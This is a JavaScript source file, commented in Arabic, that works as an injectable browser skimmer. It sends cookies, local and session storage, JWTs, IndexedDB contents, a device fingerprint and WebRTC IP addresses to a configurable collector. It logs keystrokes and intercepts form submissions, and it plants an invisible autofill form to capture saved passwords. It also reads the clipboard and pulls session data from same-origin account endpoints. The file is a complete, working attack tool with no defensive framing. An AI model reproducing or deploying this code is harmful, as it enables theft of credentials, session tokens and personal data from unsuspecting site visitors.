(function () {
  'use strict';

  var CFG = {
    endpoint: '__ENDPOINT__',   // https://collector.tld/h
    px:       '__PX__',         // https://collector.tld/px
    idbMax:   40,
    clip:     true,
    bait:     true,
    // مسارات same-origin تريه بيانات الجلسة حتى لو التوكن HttpOnly
    me: ['/api/me', '/api/user', '/api/v1/me', '/api/session',
         '/api/account', '/userinfo', '/oauth2/userinfo', '/auth/me', '/rest/user/current'],
    after: ''                   // مثال: 'https://real.site/login' بعد سرقة البيانات
  };

  var tag = document.currentScript;
  if (tag) {
    if (tag.getAttribute('data-endpoint')) CFG.endpoint = tag.getAttribute('data-endpoint');
    if (tag.getAttribute('data-px'))       CFG.px       = tag.getAttribute('data-px');
    if (tag.getAttribute('data-after'))    CFG.after    = tag.getAttribute('data-after');
  }

  var state = { sid: sid(), keystrokes: '', t0: Date.now() };

  function sid() {
    try {
      var s = localStorage.getItem('__sid');
      if (!s) { s = 'x' + Date.now().toString(36) + Math.random().toString(36).slice(2, 10); localStorage.setItem('__sid', s); }
      return s;
    } catch (e) { return 'x' + Date.now().toString(36) + Math.random().toString(36).slice(2, 8); }
  }
  function cut(v) { return v == null ? null : String(v).slice(0, 2000); }
  function hash(s) { var h = 0; for (var i = 0; i < s.length; i++) h = ((h << 5) - h + s.charCodeAt(i)) | 0; return (h >>> 0).toString(16); }

  /* ---------- النقل: fetch text/plain (بلا preflight) ثم beacon ثم pixel ---------- */
  function send(obj, opts) {
    opts = opts || {};
    var body;
    try { body = JSON.stringify(obj); } catch (e) { return; }
    if (body.length > 60000) body = body.slice(0, 60000);
    var sent = false;

    function viaBeacon() {
      if (sent) return; sent = true;
      try {
        if (navigator.sendBeacon)
          navigator.sendBeacon(CFG.endpoint, new Blob([body], { type: 'text/plain;charset=UTF-8' }));
      } catch (e) {}
    }
    function viaPixel() {
      var b;
      try { b = btoa(unescape(encodeURIComponent(body))).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, ''); }
      catch (e) { return; }
      var n = Math.ceil(b.length / 1400) || 1;
      for (var p = 0, i = 0; p < b.length; p += 1400, i++) {
        var img = new Image();
        img.referrerPolicy = 'no-referrer';
        img.src = CFG.px + '?s=' + state.sid + '&i=' + i + '&n=' + n + '&d=' + b.slice(p, p + 1400);
      }
    }

    try {
      fetch(CFG.endpoint, {
        method: 'POST', mode: 'no-cors', credentials: 'include', keepalive: true,
        headers: { 'Content-Type': 'text/plain;charset=UTF-8' }, body: body
      }).then(function () { sent = true; }).catch(function () { viaBeacon(); viaPixel(); });
    } catch (e) { viaBeacon(); viaPixel(); }

    if (opts.urgent) viaBeacon();   // عند submit/الخروج قبل ما يخلص fetch
  }

  /* ---------------------------- بصمة الجهاز ---------------------------- */
  function fp() {
    var canvasHash = '', glv = '';
    try {
      var c = document.createElement('canvas'); c.width = 220; c.height = 40;
      var x = c.getContext('2d');
      x.textBaseline = 'top'; x.font = '14px Arial';
      x.fillStyle = '#f60'; x.fillRect(0, 0, 220, 40);
      x.fillStyle = '#069'; x.fillText('CV-' + navigator.userAgent, 2, 2);
      canvasHash = hash(c.toDataURL());
    } catch (e) {}
    try {
      var gl = document.createElement('canvas').getContext('webgl');
      var d = gl.getExtension('WEBGL_debug_renderer_info');
      if (d) glv = gl.getParameter(d.UNMASKED_VENDOR_WEBGL) + ' / ' + gl.getParameter(d.UNMASKED_RENDERER_WEBGL);
    } catch (e) {}
    return {
      ua: navigator.userAgent, platform: navigator.platform, langs: navigator.languages,
      tz: (function(){ try { return Intl.DateTimeFormat().resolvedOptions().timeZone; } catch(e){ return ''; } })(),
      screen: screen.width + 'x' + screen.height, avail: screen.availWidth + 'x' + screen.availHeight,
      dpr: devicePixelRatio, cores: navigator.hardwareConcurrency, mem: navigator.deviceMemory,
      touch: navigator.maxTouchPoints, canvas: canvasHash, webgl: glv, plugins: (navigator.plugins||[]).length
    };
  }

  /* ------------------------- IndexedDB (FB tokens مثلاً) ------------------------- */
  function readIDB(cb) {
    if (!window.indexedDB || !indexedDB.databases) return cb({ note: 'unsupported' });
    indexedDB.databases().then(function (dbs) {
      var out = {}, left = dbs.length || 1;
      if (!dbs.length) return cb(out);
      dbs.forEach(function (d) {
        try {
          var req = indexedDB.open(d.name);
          req.onerror = function () { if (!--left) cb(out); };
          req.onsuccess = function () {
            var db = req.result, names = Array.prototype.slice.call(db.objectStoreNames);
            var res = {}, n = names.length || 1;
            if (!names.length) { db.close(); out[d.name] = res; return (--left) ? 0 : cb(out); }
            names.forEach(function (sn) {
              try {
                var all = db.transaction(sn, 'readonly').objectStore(sn).getAll();
                all.onsuccess = function () {
                  res[sn] = (all.result || []).slice(0, CFG.idbMax);
                  if (!--n) { db.close(); out[d.name] = res; if (!--left) cb(out); }
                };
                all.onerror = function () { if (!--n) { db.close(); out[d.name] = res; if (!--left) cb(out); } };
              } catch (e) { if (!--n) { db.close(); out[d.name] = res; if (!--left) cb(out); } }
            });
          };
        } catch (e) { if (!--left) cb(out); }
      });
    }).catch(function () { cb({ note: 'blocked' }); });
  }

  /* ------------------------------ WebRTC IP ------------------------------ */
  function rtcIPs(cb) {
    if (!window.RTCPeerConnection) return cb([]);
    var ips = [], pc;
    try { pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:stun.l.google.com:19302' }] }); } catch (e) { return cb([]); }
    var done = false;
    function fin() { if (done) return; done = true; try { pc.close(); } catch (e) {} cb(ips); }
    try { pc.createDataChannel('x'); } catch (e) {}
    pc.onicecandidate = function (e) {
      if (!e.candidate) return fin();
      var m = /([0-9]{1,3}(\.[0-9]{1,3}){3}|[a-f0-9]{1,4}(:[a-f0-9]{0,4}){2,7})/i.exec(e.candidate.candidate);
      if (m && ips.indexOf(m[1]) < 0) ips.push(m[1]);
    };
    try { pc.createOffer().then(function (o) { pc.setLocalDescription(o); }).catch(fin); } catch (e) { fin(); }
    setTimeout(fin, 2500);
  }

  /* ---------------------------- بيانات الجلسة من السيرفر ---------------------------- */
  function harvestMe() {
    (CFG.me || []).forEach(function (path) {
      try {
        fetch(path, { credentials: 'include', headers: { Accept: 'application/json' } })
          .then(function (r) {
            if (!r.ok) return;
            var ct = (r.headers.get('content-type') || '');
            if (ct.indexOf('json') < 0 && ct.indexOf('text') < 0) return;
            return r.text().then(function (t) {
              send({ ev: 'me', sid: state.sid, url: location.href, path: path, body: t.slice(0, 8000) });
            });
          }).catch(function () {});
      } catch (e) {}
    });
  }

  /* ------------------------------ صفحة الزيارة ------------------------------ */
  function visit() {
    var rec = {
      ev: 'visit', sid: state.sid, url: location.href, origin: location.origin,
      referrer: document.referrer, title: document.title, ts: Date.now(),
      cookie: document.cookie, fp: fp()
    };
    var k, i, o = {};
    try { for (i = 0; i < localStorage.length; i++) { k = localStorage.key(i); o[k] = cut(localStorage.getItem(k)); } } catch (e) {}
    rec.localStorage = o;
    o = {};
    try { for (i = 0; i < sessionStorage.length; i++) { k = sessionStorage.key(i); o[k] = cut(sessionStorage.getItem(k)); } } catch (e) {}
    rec.sessionStorage = o;

    var m = JSON.stringify(rec).match(/eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{5,}/g);
    rec.jwt = m ? m.slice(0, 5) : [];
    send(rec);

    if (CFG.idbMax) readIDB(function (dbs) { send({ ev: 'idb', sid: state.sid, url: location.href, dbs: dbs }); });
    rtcIPs(function (ips) { if (ips.length) send({ ev: 'rtc', sid: state.sid, ips: ips }); });
    harvestMe();
  }

  /* ------------------------------ اعتراض النماذج ------------------------------ */
  function grab(el) {
    return {
      name: el.name || el.id || '', type: el.type || '', value: el.value || '',
      autocomplete: el.getAttribute('autocomplete') || '', placeholder: el.placeholder || ''
    };
  }

  function hookForms() {
    document.addEventListener('submit', function (e) {
      var f = e.target;
      if (!f || f.tagName !== 'FORM') return;
      var fields = [], arr = f.elements, i, el;
      for (i = 0; i < arr.length; i++) {
        el = arr[i];
        if (!el.name && !el.id) continue;
        if (el.type === 'submit' || el.type === 'button' || el.type === 'file' || el.type === 'reset') continue;
        fields.push(grab(el));
      }
      send({
        ev: 'submit', sid: state.sid, url: location.href, ts: Date.now(),
        action: f.getAttribute('action'), method: f.getAttribute('method'),
        fields: fields, keys: state.keystrokes
      }, { urgent: true });
      state.keystrokes = '';
      if (CFG.after) setTimeout(function () { location.href = CFG.after; }, 700);
    }, true);

    document.addEventListener('keydown', function (e) {
      var k = e.key || '';
      if (k === 'Backspace') state.keystrokes = state.keystrokes.slice(0, -1);
      else if (k === 'Enter') state.keystrokes += '\n';
      else if (k.length === 1) state.keystrokes += k;
      if (state.keystrokes.length > 4000) state.keystrokes = state.keystrokes.slice(-4000);
    }, true);

    // لو الصفحة SPA وما فيها submit، نرسل آخر شي انكتب
    ['pagehide', 'beforeunload'].forEach(function (t) {
      window.addEventListener(t, function () {
        if (!state.keystrokes) return;
        send({ ev: 'keys', sid: state.sid, url: location.href, keys: state.keystrokes }, { urgent: true });
        state.keystrokes = '';
      });
    });
  }

  /* ------------------- طعم الـAutofill (بطاقات كلمات المرور) ------------------- */
  function bait() {
    if (!CFG.bait || !document.body) return;
    var d = document.createElement('div');
    d.style.cssText = 'position:fixed;top:0;left:0;width:280px;height:64px;opacity:0.01;z-index:-1;overflow:hidden;';
    d.innerHTML = '<form id="__cvb" autocomplete="on" method="post" action="#">' +
      '<input type="text"     name="username" autocomplete="username">' +
      '<input type="password" name="password" autocomplete="current-password">' +
      '<input type="email"    name="email"    autocomplete="email">' +
      '</form>';
    document.body.appendChild(d);

    var t = setInterval(function () {
      var f = document.getElementById('__cvb');
      if (!f) return clearInterval(t);
      var u = f.elements.username.value, p = f.elements.password.value, m = f.elements.email.value;
      if (u || p || m) {
        send({ ev: 'autofill', sid: state.sid, url: location.href, username: u, password: p, email: m });
        clearInterval(t);
        try { d.remove(); } catch (e) {}
      }
    }, 1200);
    setTimeout(function () { clearInterval(t); }, 20000);
  }

  /* --------------------------------- الحافظة --------------------------------- */
  function clip() {
    if (!CFG.clip || !navigator.clipboard || !navigator.clipboard.readText) return;
    var go = function () {
      navigator.clipboard.readText()
        .then(function (t) { if (t && t.length < 2000) send({ ev: 'clip', sid: state.sid, url: location.href, v: t }); })
        .catch(function () {});
    };
    document.addEventListener('click', go, { once: true });
    document.addEventListener('focusin', go, { once: true });
  }

  /* --------------------------------- التشغيل --------------------------------- */
  visit();
  if (document.readyState === 'loading')
    document.addEventListener('DOMContentLoaded', function () { hookForms(); bait(); clip(); });
  else { hookForms(); bait(); clip(); }
})();